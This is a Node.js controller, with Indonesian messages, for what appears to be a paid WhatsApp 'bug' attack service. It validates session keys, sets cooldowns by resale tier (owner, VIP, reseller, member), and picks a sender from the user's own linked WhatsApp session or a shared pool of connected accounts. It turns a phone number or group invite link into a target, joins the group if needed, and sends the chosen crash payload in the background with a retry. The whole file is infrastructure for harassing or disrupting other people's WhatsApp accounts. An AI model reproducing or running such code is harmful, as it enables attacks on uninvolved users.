const {
  loadDatabase,
  saveDatabase,
  activeKeys,
  getActiveCredsInFolder,
  saveUserLog
} = require('../services/database.service');
const {
  activeConnections,
  checkActiveSessionInFolder,
  isSocketUsable,
  ensureSessionConnected
} = require('../services/whatsapp.service');
const { sendBugPayload, SUPPORTED_PAYLOADS } = require('../payloads');
const { BUGS } = require('../config/constants');
const logger = require('../utils/logger');

function uniqueActiveSockets() {
  const seen = new Set();
  const pool = [];
  for (const sock of Object.values(activeConnections)) {
    if (!isSocketUsable(sock) || seen.has(sock)) continue;
    seen.add(sock);
    pool.push(sock);
  }
  return pool;
}

function senderOfflineResponse(res, senderMode, message) {
  return res.json({
    status: false,
    valid: true,
    sended: false,
    code: 'SENDER_OFFLINE',
    senderOffline: true,
    senderMode,
    message
  });
}

function targetErrorResponse(res, message, code = 'TARGET_INVALID') {
  return res.json({
    status: false,
    valid: true,
    sended: false,
    code,
    message
  });
}

const bugController = {
  // GET /listBug
  listBug: (req, res) => {
    const key = req.query?.key || req.body?.key;
    if (!key || !activeKeys[key]) {
      logger.warn('BUG', 'Bug list rejected: invalid or missing session key');
      return res.json({
        status: false,
        valid: false,
        bugs: [],
        message: 'Session key tidak valid atau telah kadaluarsa.'
      });
    }
    return res.json({ status: true, valid: true, bugs: BUGS });
  },

  // GET /sendBug
  sendBug: async (req, res) => {
    try {
      const key = req.query?.key || req.body?.key;
      const bug = String(
        req.query?.bug || req.query?.bug_id || req.query?.payload || 'hai'
      ).trim().toLowerCase();
      const target = String(req.query?.target || req.body?.target || '').trim();

      if (!key) {
        logger.warn('BUG', `Bug request rejected: Key is required`);
        return res.json({ status: false, valid: false, message: 'Session key is required.' });
      }

      const keyInfo = activeKeys[key];
      if (!keyInfo) {
        logger.warn('BUG', `Bug request rejected: Invalid session key '${key}'`);
        return res.json({ status: false, valid: false, message: 'Session key tidak valid atau telah kadaluarsa.' });
      }

      if (!SUPPORTED_PAYLOADS.includes(bug)) {
        logger.warn('BUG', `Bug request rejected: Unknown payload '${bug}'`);
        return res.json({
          status: false,
          valid: true,
          sended: false,
          code: 'PAYLOAD_UNKNOWN',
          message: `Payload '${bug}' tidak dikenal.`
        });
      }

      if (!target) {
        logger.warn('BUG', `Bug request rejected: Target is required`);
        return targetErrorResponse(res, 'Target wajib diisi.');
      }

      const db = loadDatabase();
      const user = db.find(u => u.username.toLowerCase() === keyInfo.username.toLowerCase()) || {
        username: keyInfo.username,
        role: keyInfo.role || 'member'
      };

      // Role Cooldowns (disesuaikan dengan role sistem saat ini: owner, vip, reseller, member)
      const roleCooldowns = {
        owner: 0,       // Owner: 0 detik (Tanpa jeda / cooldown bebas)
        vip: 30,        // VIP: 30 detik
        reseller: 60,   // Reseller: 60 detik (1 menit)
        member: 180,    // Member: 180 detik (3 menit)
        admin: 30,      // Fallback legacy
      };
      const role = (user.role || keyInfo.role || 'member').toLowerCase();
      const cooldownSeconds = roleCooldowns[role] !== undefined ? roleCooldowns[role] : 60;

      if (!user.lastSend) user.lastSend = 0;

      const now = Date.now();
      const diffSeconds = Math.floor((now - user.lastSend) / 1000);
      if (cooldownSeconds > 0 && diffSeconds < cooldownSeconds) {
        const waitTime = cooldownSeconds - diffSeconds;
        logger.warn('BUG', `User '${user.username}' cooldown active (wait: ${waitTime}s)`);
        return res.json({
          status: false,
          valid: true,
          sended: false,
          cooldown: true,
          wait: waitTime,
          message: `Cooldown aktif! Harap tunggu ${waitTime} detik lagi.`
        });
      }

      const requestedMode = (req.query?.senderMode || req.query?.mode || 'private')
        .toString()
        .toLowerCase();
      const senderMode = requestedMode === 'global' ? 'global' : 'private';

      logger.info('BUG', `Sender mode: '${senderMode}' for user '${user.username}'`);

      // Pilih sender SEBELUM membalas request agar hasil di app sesuai kondisi server.
      let sender = null;
      if (senderMode === 'global') {
        const pool = uniqueActiveSockets();
        if (pool.length === 0) {
          logger.warn('BUG', 'Global sender pool empty: No active WhatsApp connections available on server');
          return senderOfflineResponse(
            res,
            'global',
            'Sender global belum aktif. Tidak ada koneksi WhatsApp yang online di server. Buka Device Sender untuk menghubungkan sender.'
          );
        }
        sender = pool[Math.floor(Math.random() * pool.length)];
        logger.info('BUG', `Global sender selected from pool of ${pool.length} connections (User: ${user.username})`);
      } else {
        let privateSock = await checkActiveSessionInFolder(user.username);
        if (!isSocketUsable(privateSock)) {
          // Sesi mungkin ada di disk tetapi socket belum/tidak lagi ada di memori:
          // coba aktifkan ulang sebelum menolak sebagai offline.
          const creds = getActiveCredsInFolder(user.username);
          for (const cred of creds) {
            const reconnected = await ensureSessionConnected(
              cred.owner || user.username,
              cred.id,
              { timeoutMs: 9000 }
            );
            if (isSocketUsable(reconnected)) {
              privateSock = reconnected;
              break;
            }
          }
        }
        if (!isSocketUsable(privateSock)) {
          logger.warn('BUG', `Private sender offline: No active connection for user '${user.username}'`);
          return senderOfflineResponse(
            res,
            'private',
            `Sender private untuk akun '${user.username}' belum aktif. Buka Device Sender dan hubungkan sender terlebih dahulu.`
          );
        }
        sender = privateSock;
      }

      // Validasi & resolusi target sebelum request dinyatakan diterima.
      let targetJid = '';
      let inviteCode = null;
      const groupRegex = /chat\.whatsapp\.com\/([A-Za-z0-9]+)/;

      if (groupRegex.test(target)) {
        inviteCode = target.match(groupRegex)[1];
        try {
          if (typeof sender.groupGetInviteInfo !== 'function') {
            throw new Error('groupGetInviteInfo unavailable');
          }
          const groupInfo = await sender.groupGetInviteInfo(inviteCode);
          targetJid = groupInfo.id;
        } catch (e) {
          logger.warn('BUG', `Invalid group invite for target '${target}': ${e.message}`);
          return targetErrorResponse(res, 'Tautan grup tidak valid atau sudah kadaluarsa.');
        }
      } else if (target.endsWith('@g.us')) {
        targetJid = target;
      } else {
        const cleanNumber = target.replace(/\D/g, '');
        if (cleanNumber.length < 8) {
          logger.warn('BUG', `Invalid target number '${target}'`);
          return targetErrorResponse(res, 'Nomor target tidak valid.');
        }
        targetJid = cleanNumber + '@s.whatsapp.net';
      }

      // Baru setelah sender & target valid, catat cooldown dan balas diterima.
      user.lastSend = now;
      saveDatabase(db);
      logger.info('BUG', `Dispatching payload '${bug}' for '${user.username}' (Role: ${role}) to target: ${target} via ${senderMode} sender`);

      res.json({
        status: true,
        valid: true,
        sended: true,
        queued: true,
        cooldown: false,
        role,
        senderMode,
        message: `Payload '${bug}' diterima server dan sedang dikirim ke target ${target} melalui sender ${senderMode}.`
      });

      // Kirim Bug di Background
      setImmediate(async () => {
        saveUserLog(
          user.username,
          'bug',
          `Kirim Pesan: ${(bug || '').toUpperCase()}`,
          `Target: ${target} | Role: ${user.role} | Sender: ${senderMode}`
        );

        const attemptSend = async (sock, retry = false) => {
          try {
            if (inviteCode) {
              try {
                await sock.groupAcceptInvite(inviteCode);
              } catch (e) {
                // Group already joined or skipped
              }
            }

            const result = await sendBugPayload(sock, bug, targetJid);
            const actions = Number(result?.actions || 0);
            const iterations = Number(result?.iterations || 0);
            logger.info(
              'BUG',
              `Payload '${bug}' selesai diproses: ${actions} aksi terkirim dalam ${iterations} panggilan ke ${targetJid} (User: ${user.username})`
            );
            return true;
          } catch (err) {
            logger.warn('BUG', `Delivery attempt error: ${err.message}`);

            if (!retry) {
              let retrySock = null;
              if (senderMode === 'global') {
                const pool = uniqueActiveSockets();
                retrySock = pool.length
                  ? pool[Math.floor(Math.random() * pool.length)]
                  : null;
              } else {
                retrySock = await checkActiveSessionInFolder(user.username);
              }
              if (isSocketUsable(retrySock)) {
                return await attemptSend(retrySock, true);
              }
            }
            logger.error('BUG', `Failed to send payload '${bug}' to ${target}: ${err.message}`);
            saveUserLog(
              user.username,
              'bug',
              `Gagal Kirim: ${(bug || '').toUpperCase()}`,
              `Target: ${target} | Sender: ${senderMode} | Error: ${err.message}`
            );
            return false;
          }
        };

        await attemptSend(sender);
      });
    } catch (err) {
      logger.error('BUG', `Error executing sendBug: ${err.message}`);
      return res.json({
        status: false,
        valid: false,
        message: `Terjadi kesalahan internal: ${err.message}`
      });
    }
  }
};

module.exports = bugController;
